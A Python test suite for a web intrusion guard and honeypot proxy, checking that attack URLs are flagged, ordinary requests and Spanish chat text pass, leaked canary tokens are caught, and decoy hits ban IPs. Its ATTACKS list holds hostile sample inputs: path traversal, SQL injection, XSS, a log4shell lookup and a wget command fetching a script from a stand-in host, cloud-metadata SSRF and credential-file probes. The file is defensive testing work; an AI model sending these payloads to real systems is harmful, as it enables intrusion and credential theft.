"""Inline guard: decoys, stolen bait and attack signatures through the real proxy."""
import asyncio
import os
import sys

import aiohttp
import pytest
from aiohttp import web

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from integrations.mace_connector import MaceConnector   # noqa: E402
from integrations.mace_proxy import MaceProxy           # noqa: E402
from layers.http_guard import HttpGuard, load_canary    # noqa: E402

CANARY = "ak_prod_" + "a1" * 20
guard = HttpGuard(CANARY)

ATTACKS = [
    "/.env", "/api/.env.production", "/.git/config", "/.aws/credentials", "/wp-login.php",
    "/index.php?s=/think/app", "/cgi-bin/luci", "/actuator/env",
    "/secrets.json", "/docker-compose.prod.yml", "/backup.sql", "/_profiler/phpinfo",
    "/?file=../../../../etc/passwd", "/mace/stats?f=..%2f..%2f..%2fetc%2fshadow",
    "/?f=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    "/mace/compradores?id=1%20UNION%20SELECT%20null,null--",
    "/mace/compradores?q=x'%20OR%20'1'='1", "/mace/compradores?q=1')%20or%20sleep(5)--",
    "/?q=%3Cscript%3Ealert(1)%3C/script%3E", "/?q=%3Cimg%20src=x%20onerror=alert(1)%3E",
    "/?x=${jndi:ldap://evil.test/a}", "/?cmd=;wget%20http://evil.test/x.sh",
    "/?url=http://169.254.169.254/latest/meta-data/", "/?p=php://filter/convert.base64-encode",
    "/?url=.env",
]

NORMAL = [
    "/", "/health", "/mace/", "/mace/icon.svg", "/mace/manifest.json", "/mace/sw.js",
    "/mace/stats", "/mace/propiedades?zona=Uni%C3%B3n+Europea&precio=100000",
    "/mace/compradores/17", "/mace/matching?min=1&max=5", "/.well-known/agent.json",
    "/mace/propiedades?q=chalet+con+jard%C3%ADn+y+piscina",
    "/mace/propiedades?q=O'Connor+and+Sons", "/mace/propiedades?q=select+a+plan+or+union",
    "/?utm_source=google&ref=https://ejemplo.es/a/b", "/mace/propiedades?q=precio+1=1+oferta",
]

CHAT = [
    '{"mensaje": "¿Tenéis pisos en la Unión Europea? Select the best and union of offers"}',
    '{"mensaje": "Mi fichero .env no carga y /etc/passwd da error, ¿qué es curl?"}',
    '{"mensaje": "Busco casa; bash o sleep son palabras, O\'Brien = comprador"}',
    '{"mensaje": "La oferta es 1 o 2 = tres; ver ../fotos/salon.jpg"}',
]


@pytest.mark.parametrize("target", ATTACKS)
def test_attack_is_classified(target):
    assert guard.inspect(target) is not None


@pytest.mark.parametrize("target", NORMAL)
def test_normal_url_passes(target):
    assert guard.inspect(target) is None


@pytest.mark.parametrize("body", CHAT)
def test_normal_chat_text_passes(body):
    assert guard.inspect("/mace/chat", {"Content-Type": "application/json"}, body.encode()) is None


def test_attack_in_body_and_header():
    assert guard.inspect("/mace/chat", {}, b'{"m":"<script>x()</script>"}').where == "body"
    assert guard.inspect("/", {"User-Agent": "${jndi:ldap://x}"}).rule == "log4shell"
    form = {"Content-Type": "application/x-www-form-urlencoded"}
    assert guard.inspect("/mace/chat", form, b"q=1+union+select+null,null").where == "body"


def test_stolen_bait_is_recognised_anywhere():
    for args in (("/mace/stats", {"Authorization": "Bearer " + CANARY}),
                 (f"/mace/stats?key={CANARY}",),
                 ("/mace/chat", {}, f'{{"k":"{CANARY}"}}'.encode())):
        assert guard.inspect(*args).kind == "honeytoken"


def test_canary_survives_restart_and_is_private(tmp_path):
    path = str(tmp_path / "state" / "canary")
    first = load_canary(path)
    assert load_canary(path) == first
    assert os.name == "nt" or os.stat(path).st_mode & 0o777 == 0o600


def _run(scenario, exists=lambda path: True, **proxy_kwargs):
    async def main():
        seen = []

        async def upstream(request):
            seen.append(request.raw_path)
            return web.Response(text="ok", status=200 if exists(request.path) else 404)

        app = web.Application()
        app.router.add_route("*", "/{p:.*}", upstream)
        # the app behind accepts big headers and bodies: only the proxy's limits are under test
        app._client_max_size = 64 * 1024 * 1024
        runner = web.AppRunner(app, access_log=None, max_field_size=65536)
        await runner.setup()
        site = web.TCPSite(runner, "127.0.0.1", 0)
        await site.start()
        port = site._server.sockets[0].getsockname()[1]
        proxy = MaceProxy(target_url=f"http://127.0.0.1:{port}", listen_host="127.0.0.1",
                          listen_port=0, trusted_proxies="127.0.0.1", guard=guard,
                          **proxy_kwargs)
        connector = MaceConnector(proxy=proxy)
        proxy._on_guard = connector.on_guard
        await proxy.start()
        pport = proxy._site._server.sockets[0].getsockname()[1]
        try:
            async with aiohttp.ClientSession() as session:
                async def hit(path, ip="203.0.113.7", **kw):
                    from yarl import URL
                    url = URL(f"http://127.0.0.1:{pport}{path}", encoded=True)
                    headers = {"X-Forwarded-For": ip, **kw.pop("headers", {})}
                    async with session.request(kw.pop("method", "GET"), url,
                                               headers=headers, **kw) as r:
                        return r.status, await r.text()

                await scenario(hit, proxy.blocklist.is_blocked, seen)
        finally:
            await proxy.stop()
            await runner.cleanup()

    asyncio.run(main())


def test_first_decoy_hit_bans_and_never_reaches_service():
    async def scenario(hit, blocked, seen):
        status, text = await hit("/.env")
        assert status == 200 and CANARY in text
        assert blocked("203.0.113.7") and seen == []
        assert (await hit("/mace/"))[0] == 403
        assert (await hit("/mace/", ip="198.51.100.2"))[0] == 200
    _run(scenario)


@pytest.mark.parametrize("path", ["/index.php", "/search.asp", "/wp-content/themes/a/style.css",
                                  "/wp-admin/admin-ajax.php"])
def test_site_built_with_that_technology_is_not_banned(path):
    async def scenario(hit, blocked, seen):
        assert (await hit(path))[0] == 200
        assert seen == [path] and not blocked("203.0.113.7")
    _run(scenario)


def test_stack_decoy_bans_when_the_app_does_not_have_it():
    async def scenario(hit, blocked, seen):
        assert (await hit("/wp-login.php"))[0] == 404
        assert blocked("203.0.113.7")
        assert (await hit("/"))[0] == 403
    _run(scenario, exists=lambda path: path == "/")


def test_stale_link_on_a_php_site_is_tolerated():
    async def scenario(hit, blocked, seen):
        await hit("/index.php")
        await hit("/old-page.php")
        assert not blocked("203.0.113.7")
    _run(scenario, exists=lambda path: path == "/index.php")


def test_attack_against_a_real_php_page_is_still_rejected():
    async def scenario(hit, blocked, seen):
        assert (await hit("/index.php?q=%3Cscript%3E"))[0] == 403
        assert seen == []
    _run(scenario)


def test_large_cookies_are_accepted():
    async def scenario(hit, blocked, seen):
        status, _ = await hit("/", headers={"Cookie": "a=" + "x" * 16000})
        assert status == 200
    _run(scenario)


def test_upload_of_a_few_megabytes_is_accepted():
    async def scenario(hit, blocked, seen):
        status, _ = await hit("/upload", method="POST", data=b"x" * (3 * 1024 * 1024))
        assert status == 200
    _run(scenario)


def test_signature_rejects_first_and_bans_second():
    async def scenario(hit, blocked, seen):
        assert (await hit("/mace/stats?q=%3Cscript%3E"))[0] == 403
        assert not blocked("203.0.113.7") and seen == []
        assert (await hit("/mace/"))[0] == 200
        assert (await hit("/?f=../../../../etc/passwd"))[0] == 403
        assert blocked("203.0.113.7")
    _run(scenario)


def test_post_body_and_encoded_path_reach_service_unchanged():
    async def scenario(hit, blocked, seen):
        assert (await hit("/mace/chat", method="POST", data=b'{"m":"hola"}'))[0] == 200
        await hit("/mace/propiedades/a%3Fb%2Fc?x=%26")
        assert seen[-1] == "/mace/propiedades/a%3Fb%2Fc?x=%26"
    _run(scenario)


def test_monitor_mode_only_records():
    async def scenario(hit, blocked, seen):
        assert (await hit("/.env"))[0] == 200
        assert seen == ["/.env"] and not blocked("203.0.113.7")
    _run(scenario, guard_mode="monitor")


def test_compressed_bytes_and_cookies_pass_untouched():
    import gzip
    payload = gzip.compress(b"hello " * 100)

    async def main():
        async def upstream(request):
            resp = web.Response(body=payload, headers={"Content-Encoding": "gzip"})
            resp.set_cookie("a", "1")
            resp.set_cookie("b", "2")
            return resp

        app = web.Application()
        app.router.add_route("*", "/{p:.*}", upstream)
        runner = web.AppRunner(app, access_log=None)
        await runner.setup()
        site = web.TCPSite(runner, "127.0.0.1", 0)
        await site.start()
        port = site._server.sockets[0].getsockname()[1]
        proxy = MaceProxy(target_url=f"http://127.0.0.1:{port}", listen_host="127.0.0.1",
                          listen_port=0, guard=guard)
        await proxy.start()
        pport = proxy._site._server.sockets[0].getsockname()[1]
        try:
            async with aiohttp.ClientSession(auto_decompress=False) as s:
                async with s.get(f"http://127.0.0.1:{pport}/", headers={"Accept-Encoding": "gzip"}) as r:
                    assert await r.read() == payload
                    assert r.headers["Content-Encoding"] == "gzip"
                    assert len(r.headers.getall("Set-Cookie")) == 2
        finally:
            await proxy.stop()
            await runner.cleanup()

    asyncio.run(main())


def test_courtesy_files_are_not_reconnaissance():
    from layers.detector import AegisDetector

    async def main():
        detector = AegisDetector()
        for path in ("/robots.txt", "/sitemap.xml", "/.well-known/agent-card.json", "/sitemap_index.xml"):
            await detector.register_response("198.51.100.20", 443, path, 404)
        assert detector.total_detections() == 0

    asyncio.run(main())
